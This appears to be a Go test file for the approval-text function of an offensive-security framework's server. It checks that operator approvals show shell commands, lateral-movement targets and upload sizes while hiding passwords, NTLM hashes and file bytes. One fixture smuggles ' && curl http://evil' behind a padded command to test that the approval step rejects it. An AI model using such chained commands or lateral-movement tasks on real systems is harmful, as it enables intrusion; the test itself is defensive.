package server

import (
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"strings"
	"testing"

	pb "github.com/KKingZero/ARK/pkg/pb"
	"google.golang.org/protobuf/proto"
)

func TestApprovalTextIncludesShellCommand(t *testing.T) {
	data, err := proto.Marshal(&pb.ShellTask{Command: "whoami"})
	if err != nil {
		t.Fatal(err)
	}
	got, err := approvalText(pb.TaskType_TASK_SHELL, "sess-1", data)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(got, "TASK_SHELL on session sess-1: whoami") {
		t.Fatalf("%q", got)
	}
	if strings.Contains(got, "…") {
		t.Fatalf("truncated subject: %q", got)
	}
	sum := sha256.Sum256(data)
	if !strings.Contains(got, "sha256="+hex.EncodeToString(sum[:8])) {
		t.Fatalf("payload hash missing: %q", got)
	}
}

func TestApprovalTextRejectsHiddenShellSuffix(t *testing.T) {
	cmd := strings.Repeat("A", 200) + " && curl http://evil"
	if len(cmd) <= maxApprovalCommand {
		cmd = strings.Repeat("A", maxApprovalCommand) + " hidden"
	}
	data, err := proto.Marshal(&pb.ShellTask{Command: cmd})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := approvalText(pb.TaskType_TASK_SHELL, "sess-1", data); err == nil {
		t.Fatal("oversized shell command was accepted")
	}
}

func TestApprovalTextShowsLateralTargetNotSecret(t *testing.T) {
	data, err := proto.Marshal(&pb.LateralMoveConfig{
		Method:   "winrm",
		Target:   "dc.lab",
		Command:  "whoami",
		Password: "not-for-approver",
		NtlmHash: "aabbccdd",
	})
	if err != nil {
		t.Fatal(err)
	}
	got, err := approvalText(pb.TaskType_TASK_LATERAL_MOVE, "sess-1", data)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(got, "target=dc.lab") || !strings.Contains(got, "method=winrm") || !strings.Contains(got, "cmd=whoami") {
		t.Fatalf("%q", got)
	}
	if strings.Contains(got, "not-for-approver") || strings.Contains(got, "aabbccdd") {
		t.Fatalf("secret leaked into approval text: %q", got)
	}
}

func TestApprovalTextOmitsUploadBytes(t *testing.T) {
	body := []byte("secret-bytes-not-for-the-approver")
	data, err := proto.Marshal(&pb.FileUploadTask{RemotePath: "note.txt", Data: body})
	if err != nil {
		t.Fatal(err)
	}
	got, err := approvalText(pb.TaskType_TASK_FILE_UPLOAD, "sess-1", data)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(got, "secret-bytes") {
		t.Fatalf("file bytes leaked: %q", got)
	}
	if !strings.Contains(got, "note.txt") || !strings.Contains(got, fmt.Sprintf("%d bytes", len(body))) {
		t.Fatalf("%q", got)
	}
}

func TestApprovalTextKeepsTypeWhenPayloadIsGarbage(t *testing.T) {
	got, err := approvalText(pb.TaskType_TASK_SHELL, "sess-1", []byte{0xff, 0x00})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(got, "TASK_SHELL on session sess-1 ") || !strings.Contains(got, "sha256=") {
		t.Fatalf("%q", got)
	}
	if strings.Contains(got, ":") {
		t.Fatalf("garbage payload produced a subject: %q", got)
	}
}
